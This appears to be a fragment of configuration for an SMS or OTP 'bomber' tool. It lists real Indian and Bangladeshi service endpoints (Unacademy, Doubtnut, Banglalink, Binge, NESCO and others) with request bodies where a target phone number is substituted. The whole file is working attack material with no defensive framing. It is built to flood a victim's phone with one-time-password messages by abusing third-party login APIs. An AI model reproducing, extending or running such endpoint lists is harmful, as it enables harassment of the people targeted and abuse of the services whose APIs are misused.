P('GoPlus', 'POST', 'https://goplus.in/v3/auth/user/otp',
  jh(), {'phoneNumber': '$c', 'newDevice': False, 'policyPerused': True},
  src="swb", tags="IN")

P('Doubtnut', 'POST', 'https://api.doubtnut.com/v4/student/login',
  jh(), {'phone_number': '$c', 'is_web': '3'},
  src="swb", tags="IN")

P('Unacademy', 'POST', 'https://unacademy.com/api/v3/user/user_check/?enable-email=true',
  jh(), {'phone': '$c', 'country_code': 'IN', 'otp_type': 1, 'email': '', 'send_otp': True, 'is_un_teach_user': False},
  src="swb", tags="IN")

P('My11Circle', 'POST', 'https://www.my11circle.com/api/fl/auth/v3/getOtp',
  jh(), {'mobile': '$c', 'deviceId': '03aa8dc4-6f14-4ac1-aa16-f64fe5f250a1', 'deviceName': '', 'refCode': '', 'isPlaycircle': False},
  src="swb", tags="IN")

P('RummyCircle', 'POST', 'https://www.rummycircle.com/api/fl/auth/v3/getOtp',
  jh(), {'mobile': '$c', 'deviceId': '6ebd671c-a5f7-4baa-904b-89d4f898ee79', 'deviceName': '', 'refCode': '', 'isPlaycircle': False},
  src="swb", tags="IN")

P('Eat-Z', 'POST', 'https://api.eat-z.com/auth/customer/signin',
  jh(), {'username': '$c'},
  src="swb", tags="IN")

P('Doctime BD', 'POST', 'https://admin.doctime.com.bd/api/otp/send',
  jh(), {'contact': '$p0'},
  src="swb", tags="BD")

P('Banglalink Assets', 'POST', 'https://assetliteapi.banglalink.net/api/v1/user/otp-login/request',
  jh(), {'mobile': '$p0'},
  src="swb", tags="BD")

P('Binge', 'GET', 'https://ss.binge.buzz/otp/send/phone=$p0',
  {"user-agent": UA9}, None, "none",
  src="swb", tags="BD")

P('Binge', 'POST', 'https://ss.binge.buzz/otp/send/login',
  jh(), {'phone': '$p0', 'applicationChannel': 'WEB_APP'},
  src="swb", tags="BD")

P('Ultra Net RN', 'GET', 'http://ultranetrn.com.br/fonts/api.php?number=$p0',
  {"user-agent": UA9}, None, "none",
  src="swb", tags="BD")

P('eCourier', 'GET', 'https://backoffice.ecourier.com.bd/api/web/individual-send-otp?mobile=$p0',
  {"user-agent": UA9}, None, "none",
  src="swb", tags="BD")

P('Eonbazar', 'POST', 'https://app.eonbazar.com/api/auth/login',
  jh(), {'method': 'otp', 'mobile': '$p0'},
  src="swb", tags="BD")

P('NESCO', 'POST', 'http://nesco.sslwireless.com/api/v1/login',
  jh(), {'phone_number': '$p0'},
  src="swb", tags="BD")

P('Quizgiri', 'POST', 'https://developer.quizgiri.xyz/api/v2.0/send-otp',
  jh(), {'country_code': '+880', 'phone': '$p0'},
  src="swb", tags="BD")

P('Hoichoi (ViewLift)', 'POST', 'https://prod-api.viewlift.com/identity/signup?site=hoichoitv',
  jh(), {'phoneNumber': '$p0', 'requestType': 'send', 'emailConsent': True, 'whatsappConsent': True},
  src="swb", tags="BD")

